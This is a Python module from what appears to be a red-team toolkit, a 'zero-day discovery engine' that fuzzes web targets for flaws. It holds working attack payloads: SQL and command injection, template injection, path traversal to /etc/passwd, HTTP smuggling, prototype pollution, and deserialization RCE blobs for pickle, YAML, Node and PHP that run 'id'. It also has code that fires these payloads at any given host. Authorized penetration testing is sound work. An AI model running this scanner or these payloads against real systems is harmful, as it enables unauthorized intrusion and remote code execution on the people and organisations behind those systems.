"""ARES Red Team - Zero-Day Discovery Engine
Finds novel vulnerabilities through behavioral fuzzing, timing analysis,
response differential analysis, and protocol abuse. Doesn't rely on
known CVEs — discovers NEW attack paths.
For authorized penetration testing exercises only.
"""

from __future__ import annotations
import asyncio
import base64
import hashlib
import random
import re
import string
import struct
import time
import urllib.parse
from dataclasses import dataclass, field
from typing import Optional

from tools.red.web_exploit import _http_request


@dataclass
class ZeroDayFinding:
    finding_type: str  # crash, timing, differential, overflow, format_string, race, deserialization
    endpoint: str
    param: str = ""
    payload: str = ""
    evidence: str = ""
    severity: str = "medium"
    rce_potential: bool = False
    description: str = ""

    def to_dict(self):
        return {k: v for k, v in self.__dict__.items() if v}


# ===================================================================
# SMART FUZZING — Generate payloads that find bugs, not just match sigs
# ===================================================================

def _gen_overflow_payloads() -> list[tuple[str, str]]:
    """Generate buffer overflow test payloads."""
    payloads = []
    # Classic lengths that trigger overflows
    for length in [256, 512, 1024, 2048, 4096, 8192, 10000, 65535]:
        payloads.append((f"A" * length, f"overflow_{length}"))
    # Format string
    payloads.append(("%s" * 50, "format_string_%s"))
    payloads.append(("%x" * 50, "format_string_%x"))
    payloads.append(("%n" * 20, "format_string_%n"))
    payloads.append(("%p" * 50, "format_string_%p"))
    # Integer overflow
    payloads.append(("2147483647", "int32_max"))
    payloads.append(("2147483648", "int32_overflow"))
    payloads.append(("-1", "negative_int"))
    payloads.append(("4294967295", "uint32_max"))
    payloads.append(("9999999999999999999", "huge_int"))
    payloads.append(("0", "zero"))
    payloads.append(("0.000000001", "tiny_float"))
    payloads.append(("NaN", "nan"))
    payloads.append(("Infinity", "infinity"))
    # Null/special
    payloads.append(("\x00", "null_byte"))
    payloads.append(("\x00" * 100, "null_spray"))
    payloads.append(("\xff" * 100, "xff_spray"))
    payloads.append(("\r\n" * 50, "crlf_spray"))
    return payloads


def _gen_protocol_abuse_payloads() -> list[tuple[str, str]]:
    """Payloads that abuse protocol parsing."""
    payloads = []
    # HTTP smuggling
    payloads.append(("Transfer-Encoding: chunked\r\n0\r\n\r\nGET /admin HTTP/1.1\r\nHost: x\r\n\r\n", "http_smuggle"))
    # HTTP header injection
    payloads.append(("value\r\nX-Injected: true", "header_inject"))
    payloads.append(("value\r\nSet-Cookie: admin=true", "cookie_inject"))
    # URL parsing confusion
    payloads.append(("http://evil.com\\@target.com", "url_backslash"))
    payloads.append(("http://target.com%00.evil.com", "url_null"))
    payloads.append(("http://target.com%2f..%2f..%2fetc%2fpasswd", "url_double_encode"))
    # Unicode abuse
    payloads.append(("\u0000", "unicode_null"))
    payloads.append(("\uff0e\uff0e\uff0f", "unicode_dots_slash"))  # ．．／
    payloads.append(("\u2025\u2025/", "unicode_two_dot_leader"))
    # JSON injection
    payloads.append(('{"__proto__":{"admin":true}}', "prototype_pollution"))
    payloads.append(('{"constructor":{"prototype":{"admin":true}}}', "proto_pollution_2"))
    return payloads


def _gen_deserialization_payloads() -> list[tuple[bytes, str]]:
    """Generate deserialization attack payloads for various languages."""
    payloads = []
    # PHP serialize
    payloads.append((b'O:8:"stdClass":1:{s:4:"exec";s:2:"id";}', "php_serialize"))
    payloads.append((b'a:1:{s:4:"test";O:8:"stdClass":0:{}}', "php_array_obj"))
    # Python pickle (calc marker)
    payloads.append((b'\x80\x04\x95\x1a\x00\x00\x00\x00\x00\x00\x00\x8c\x05posix\x8c\x06system\x93\x8c\x02id\x85R.', "python_pickle"))
    # Java serialized object marker
    payloads.append((b'\xac\xed\x00\x05', "java_serial_marker"))
    # Node.js/JSON
    payloads.append((b'{"rce":"_$$ND_FUNC$$_function(){require(\'child_process\').exec(\'id\')}"}', "nodejs_funcster"))
    # YAML
    payloads.append((b'!!python/object/apply:os.system ["id"]', "yaml_rce"))
    payloads.append((b'!!python/object/new:subprocess.check_output [["id"]]', "yaml_subprocess"))
    return payloads


# ===================================================================
# TIMING ANALYSIS — Find blind vulns via response time differences
# ===================================================================

async def timing_analysis(target: str, port: int, path: str, param: str,
                           use_tls: bool = False) -> list[ZeroDayFinding]:
    """Detect blind vulnerabilities via response timing differences."""
    findings = []

    # Get baseline timing
    times_normal = []
    for _ in range(3):
        start = time.time()
        await _http_request(target, port, f"{path}?{param}=test", use_tls=use_tls)
        times_normal.append(time.time() - start)
    baseline = sum(times_normal) / len(times_normal)

    # Test payloads that cause delays
    delay_payloads = [
        # SQL time-based
        ("1' AND SLEEP(3)--", "blind_sqli_sleep"),
        ("1' AND (SELECT * FROM (SELECT SLEEP(3))a)--", "blind_sqli_subquery"),
        ("1'; WAITFOR DELAY '0:0:3'--", "blind_sqli_waitfor"),
        ("1' AND pg_sleep(3)--", "blind_sqli_pgsleep"),
        # Command injection time-based
        ("; sleep 3", "blind_cmdi_sleep"),
        ("| sleep 3", "blind_cmdi_pipe"),
        ("$(sleep 3)", "blind_cmdi_subshell"),
        ("`sleep 3`", "blind_cmdi_backtick"),
        # SSTI time-based
        ("{{range .}}{{end}}", "ssti_go_range"),
        ("{% for i in range(99999999) %}a{% endfor %}", "ssti_jinja_loop"),
        # ReDoS
        ("a]" * 25 + "!", "redos_bracket"),
        ("(a+)+$" + "a" * 30 + "!", "redos_backtrack"),
        # XXE time-based
        ('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://192.0.2.1/">]><root>&xxe;</root>', "blind_xxe"),
    ]

    for payload, name in delay_payloads:
        encoded = urllib.parse.quote(payload)
        start = time.time()
        await _http_request(target, port, f"{path}?{param}={encoded}", use_tls=use_tls, timeout=8)
        elapsed = time.time() - start

        # If response took significantly longer than baseline
        if elapsed > baseline + 2.5:
            findings.append(ZeroDayFinding(
                finding_type="timing",
                endpoint=path,
                param=param,
                payload=payload,
                evidence=f"Baseline: {baseline:.2f}s, Payload: {elapsed:.2f}s (delta: {elapsed - baseline:.2f}s)",
                severity="high",
                rce_potential="cmdi" in name or "sqli" in name,
                description=f"Timing anomaly detected with {name} payload",
            ))

    return findings


# ===================================================================
# RESPONSE DIFFERENTIAL — Find vulns by comparing response differences
# ===================================================================

async def differential_analysis(target: str, port: int, path: str, param: str,
                                  use_tls: bool = False) -> list[ZeroDayFinding]:
    """Detect vulnerabilities by analyzing response differences."""
    findings = []

    # Get baseline response
    _, baseline_body, baseline_headers = await _http_request(
        target, port, f"{path}?{param}=normalvalue", use_tls=use_tls)
    baseline_len = len(baseline_body)
    baseline_hash = hashlib.md5(baseline_body.encode()).hexdigest()

    # Test payloads and compare responses
    test_payloads = [
        # SQL injection differentials
        ("1' OR '1'='1", "sqli_true"),
        ("1' OR '1'='2", "sqli_false"),
        ("1' AND '1'='1", "sqli_and_true"),
        ("1' AND '1'='2", "sqli_and_false"),
        ("1 OR 1=1", "sqli_int_true"),
        ("1 OR 1=2", "sqli_int_false"),
        # XSS reflection
        ("<b>ARES_REFLECT</b>", "xss_reflect"),
        ("{{7*7}}", "ssti_49"),
        ("${7*7}", "ssti_el_49"),
        # Path traversal
        ("../../../etc/passwd", "lfi_passwd"),
        ("....//....//etc/passwd", "lfi_bypass"),
        # Error triggering
        ("'", "single_quote"),
        ('"', "double_quote"),
        ("\\", "backslash"),
        ("${}", "empty_expression"),
        ("#{}", "ruby_expression"),
        ("{%%}", "template_tag"),
        # Special values
        ("null", "null_value"),
        ("undefined", "undefined_value"),
        ("true", "bool_true"),
        ("false", "bool_false"),
        ("[]", "empty_array"),
        ("{}", "empty_object"),
        ("0", "zero"),
        ("-1", "negative"),
    ]

    responses = {}
    for payload, name in test_payloads:
        encoded = urllib.parse.quote(payload)
        status, body, headers = await _http_request(
            target, port, f"{path}?{param}={encoded}", use_tls=use_tls)
        responses[name] = {
            "status": status, "body_len": len(body),
            "hash": hashlib.md5(body.encode()).hexdigest(),
            "body": body,
        }

    # Analyze differentials
    # 1. SQL injection: true/false produce different responses
    sqli_true = responses.get("sqli_true", {})
    sqli_false = responses.get("sqli_false", {})
    if sqli_true and sqli_false:
        if sqli_true.get("body_len", 0) != sqli_false.get("body_len", 0):
            if sqli_true.get("hash") != sqli_false.get("hash"):
                findings.append(ZeroDayFinding(
                    finding_type="differential",
                    endpoint=path, param=param,
                    payload="1' OR '1'='1 vs 1' OR '1'='2",
                    evidence=f"True: {sqli_true['body_len']}B, False: {sqli_false['body_len']}B",
                    severity="critical",
                    rce_potential=True,
                    description="Boolean-based SQL injection (response length differential)",
                ))

    # 2. SSTI: check if math was evaluated
    ssti_49 = responses.get("ssti_49", {})
    if ssti_49 and "49" in ssti_49.get("body", ""):
        findings.append(ZeroDayFinding(
            finding_type="differential",
            endpoint=path, param=param,
            payload="{{7*7}}",
            evidence="Server evaluated {{7*7}} = 49",
            severity="critical",
            rce_potential=True,
            description="Server-Side Template Injection confirmed",
        ))

    ssti_el = responses.get("ssti_el_49", {})
    if ssti_el and "49" in ssti_el.get("body", ""):
        findings.append(ZeroDayFinding(
            finding_type="differential",
            endpoint=path, param=param,
            payload="${7*7}",
            evidence="Server evaluated ${7*7} = 49",
            severity="critical",
            rce_potential=True,
            description="Expression Language Injection confirmed",
        ))

    # 3. XSS: check reflection
    xss = responses.get("xss_reflect", {})
    if xss and "<b>ARES_REFLECT</b>" in xss.get("body", ""):
        findings.append(ZeroDayFinding(
            finding_type="differential",
            endpoint=path, param=param,
            payload="<b>ARES_REFLECT</b>",
            evidence="HTML reflected without encoding",
            severity="high",
            description="Reflected XSS - HTML tags not sanitized",
        ))

    # 4. LFI: check for passwd content
    lfi = responses.get("lfi_passwd", {})
    if lfi and "root:" in lfi.get("body", ""):
        findings.append(ZeroDayFinding(
            finding_type="differential",
            endpoint=path, param=param,
            payload="../../../etc/passwd",
            evidence="File contents: /etc/passwd",
            severity="critical",
            rce_potential=True,
            description="Local File Inclusion confirmed",
        ))

    # 5. Error-based: check if quotes trigger errors
    for name in ["single_quote", "double_quote", "backslash"]:
        resp = responses.get(name, {})
        body = resp.get("body", "").lower()
        if any(err in body for err in ["error", "exception", "warning", "syntax",
                                         "unexpected", "fatal", "stack trace",
                                         "debug", "traceback"]):
            if resp.get("hash") != baseline_hash:
                findings.append(ZeroDayFinding(
                    finding_type="differential",
                    endpoint=path, param=param,
                    payload=name.replace("_", " "),
                    evidence=body[:150],
                    severity="medium",
                    description=f"Error triggered by {name} - potential injection point",
                ))
                break

    # 6. Crash detection: check for 500 errors
    for name, resp in responses.items():
        if resp.get("status") == 500 and baseline_len > 0:
            findings.append(ZeroDayFinding(
                finding_type="crash",
                endpoint=path, param=param,
                payload=name,
                evidence=f"HTTP 500 triggered by {name}",
                severity="high",
                rce_potential=True,
                description=f"Server crash/error on {name} - possible memory corruption or unhandled exception",
            ))
            break

    return findings


# ===================================================================
# OVERFLOW FUZZING — Crash the target to find memory corruption
# ===================================================================

async def overflow_fuzzing(target: str, port: int, path: str, param: str,
                            use_tls: bool = False) -> list[ZeroDayFinding]:
    """Fuzz for buffer overflows and format string bugs."""
    findings = []

    for payload, name in _gen_overflow_payloads():
        encoded = urllib.parse.quote(payload)
        test_path = f"{path}?{param}={encoded}"

        try:
            status, body, _ = await _http_request(target, port, test_path, use_tls=use_tls, timeout=5)
        except Exception:
            # Connection error might indicate crash
            findings.append(ZeroDayFinding(
                finding_type="crash",
                endpoint=path, param=param,
                payload=f"{name} ({len(payload)} bytes)",
                evidence="Connection error - possible crash",
                severity="critical",
                rce_potential=True,
                description=f"Target crashed or disconnected on {name} payload",
            ))
            continue

        if status == 500:
            findings.append(ZeroDayFinding(
                finding_type="overflow" if "overflow" in name else "format_string",
                endpoint=path, param=param,
                payload=f"{name} ({len(payload)} bytes)",
                evidence=f"HTTP 500 on {name}",
                severity="high",
                rce_potential=True,
                description=f"Server error on {name} - potential memory corruption",
            ))

        # Format string: check if %x/%p leaked memory addresses
        if "format_string" in name and status == 200:
            hex_addrs = re.findall(r'0x[0-9a-fA-F]{6,16}', body)
            if hex_addrs:
                findings.append(ZeroDayFinding(
                    finding_type="format_string",
                    endpoint=path, param=param,
                    payload=name,
                    evidence=f"Leaked addresses: {', '.join(hex_addrs[:5])}",
                    severity="critical",
                    rce_potential=True,
                    description="Format string vulnerability - memory addresses leaked",
                ))

    return findings


# ===================================================================
# DESERIALIZATION FUZZING
# ===================================================================

async def deserialization_fuzzing(target: str, port: int, path: str,
                                   use_tls: bool = False) -> list[ZeroDayFinding]:
    """Test for insecure deserialization vulnerabilities."""
    findings = []

    content_types = [
        "application/x-java-serialized-object",
        "application/x-php-serialized",
        "application/python-pickle",
        "application/json",
        "application/xml",
        "application/x-yaml",
        "text/yaml",
    ]

    for payload_bytes, name in _gen_deserialization_payloads():
        for ct in content_types:
            try:
                # Send as POST body
                status, body, _ = await _http_request(
                    target, port, path, method="POST",
                    body=payload_bytes.decode("latin-1"),
                    use_tls=use_tls,
                    headers={"Content-Type": ct})

                if status == 500:
                    findings.append(ZeroDayFinding(
                        finding_type="deserialization",
                        endpoint=path,
                        payload=name,
                        evidence=f"500 error on {name} with {ct}",
                        severity="high",
                        rce_potential=True,
                        description=f"Deserialization error triggered ({name})",
                    ))

                if status == 200 and "uid=" in body:
                    findings.append(ZeroDayFinding(
                        finding_type="deserialization",
                        endpoint=path,
                        payload=name,
                        evidence=body[:200],
                        severity="critical",
                        rce_potential=True,
                        description=f"DESERIALIZATION RCE via {name}!",
                    ))
                    return findings

            except Exception:
                continue

    # Also test via cookies and headers
    for payload_bytes, name in _gen_deserialization_payloads()[:3]:
        b64 = base64.b64encode(payload_bytes).decode()
        for cookie_name in ["session", "token", "data", "state", "viewstate"]:
            status, body, _ = await _http_request(
                target, port, path, use_tls=use_tls,
                headers={"Cookie": f"{cookie_name}={b64}"})
            if status == 500:
                findings.append(ZeroDayFinding(
                    finding_type="deserialization",
                    endpoint=path,
                    payload=f"{name} via cookie:{cookie_name}",
                    evidence=f"500 on deserialized cookie",
                    severity="high",
                    rce_potential=True,
                    description=f"Cookie deserialization vulnerability ({cookie_name})",
                ))

    return findings


# ===================================================================
# RACE CONDITION TESTING
# ===================================================================

async def race_condition_test(target: str, port: int, path: str,
                                use_tls: bool = False) -> list[ZeroDayFinding]:
    """Test for race conditions via concurrent requests."""
    findings = []

    # Fire many requests simultaneously to the same endpoint
    async def _fire():
        return await _http_request(target, port, path, use_tls=use_tls)

    # 20 concurrent requests
    tasks = [_fire() for _ in range(20)]
    results = await asyncio.gather(*tasks, return_exceptions=True)

    statuses = [r[0] for r in results if isinstance(r, tuple)]
    bodies = [r[1] for r in results if isinstance(r, tuple)]
    errors = [r for r in results if isinstance(r, Exception)]

    # Check for inconsistent responses (sign of race condition)
    unique_statuses = set(statuses)
    unique_lengths = set(len(b) for b in bodies)

    if len(unique_statuses) > 1 or (len(unique_lengths) > 2 and len(bodies) > 5):
        findings.append(ZeroDayFinding(
            finding_type="race",
            endpoint=path,
            evidence=f"Statuses: {unique_statuses}, Unique body lengths: {len(unique_lengths)}",
            severity="medium",
            description="Inconsistent responses under concurrent load - possible race condition",
        ))

    if errors:
        findings.append(ZeroDayFinding(
            finding_type="race",
            endpoint=path,
            evidence=f"{len(errors)}/{len(results)} requests failed under load",
            severity="medium",
            description="Errors under concurrent load - possible resource exhaustion or race condition",
        ))

    return findings


# ===================================================================
# MASTER ZERO-DAY SCANNER
# ===================================================================

async def zero_day_scan(target: str, port: int = 80,
                         use_tls: bool = False) -> list[ZeroDayFinding]:
    """Run all zero-day discovery techniques against a target.

    This doesn't rely on known CVEs. It finds NEW vulnerabilities through:
    1. Response differential analysis
    2. Timing-based blind detection
    3. Buffer overflow / format string fuzzing
    4. Deserialization testing
    5. Race condition detection
    """
    all_findings = []

    # Discover endpoints first
    from tools.red.web_exploit import fuzz_endpoints
    endpoints = await fuzz_endpoints(target, port, use_tls, concurrency=50)

    live_paths = ["/"]
    for ep in endpoints:
        if ep.status_code == 200:
            parsed = urllib.parse.urlparse(ep.url)
            if parsed.path not in live_paths:
                live_paths.append(parsed.path)

    # Common params to test
    params = ["id", "q", "search", "name", "user", "page", "file",
              "cmd", "action", "input", "data", "value", "key",
              "token", "redirect", "url", "path", "type", "format"]

    # Run all analysis on each endpoint/param combo (limit scope for speed)
    for path in live_paths[:10]:
        for param in params[:8]:
            # Differential analysis (fastest, most findings)
            diff = await differential_analysis(target, port, path, param, use_tls)
            all_findings.extend(diff)

            # If we found something critical, do deeper analysis
            if any(f.severity == "critical" for f in diff):
                timing = await timing_analysis(target, port, path, param, use_tls)
                all_findings.extend(timing)

        # Overflow fuzzing on each path (param-independent for some)
        for param in params[:3]:
            overflow = await overflow_fuzzing(target, port, path, param, use_tls)
            all_findings.extend(overflow)

    # Deserialization on main endpoints
    for path in live_paths[:5]:
        deser = await deserialization_fuzzing(target, port, path, use_tls)
        all_findings.extend(deser)

    # Race condition on auth/payment/state-changing endpoints
    auth_paths = [p for p in live_paths if any(w in p for w in ["login", "auth", "admin", "api"])]
    for path in auth_paths[:3]:
        race = await race_condition_test(target, port, path, use_tls)
        all_findings.extend(race)

    # Deduplicate
    seen = set()
    unique = []
    for f in all_findings:
        key = f"{f.finding_type}:{f.endpoint}:{f.param}:{f.payload}"
        if key not in seen:
            seen.add(key)
            unique.append(f)

    return sorted(unique, key=lambda f: {"critical": 0, "high": 1, "medium": 2, "low": 3}.get(f.severity, 4))


def zero_day_summary(findings: list[ZeroDayFinding]) -> str:
    """Generate summary of zero-day findings."""
    rce_count = len([f for f in findings if f.rce_potential])
    lines = [
        f"\n{'='*65}",
        f"  ARES ZERO-DAY DISCOVERY ENGINE",
        f"{'='*65}",
        f"  Total findings:    {len(findings)}",
        f"  RCE potential:     {rce_count}",
        f"  Critical:          {len([f for f in findings if f.severity == 'critical'])}",
        f"  High:              {len([f for f in findings if f.severity == 'high'])}",
        f"{'='*65}",
    ]
    for f in findings:
        rce = " [RCE!]" if f.rce_potential else ""
        lines.append(f"\n  [{f.severity.upper():8s}] {f.finding_type.upper()}: {f.description}{rce}")
        lines.append(f"    Endpoint: {f.endpoint}?{f.param}=")
        lines.append(f"    Payload:  {f.payload[:60]}")
        if f.evidence:
            lines.append(f"    Evidence: {f.evidence[:70]}")
    lines.append(f"\n{'='*65}\n")
    return "\n".join(lines)
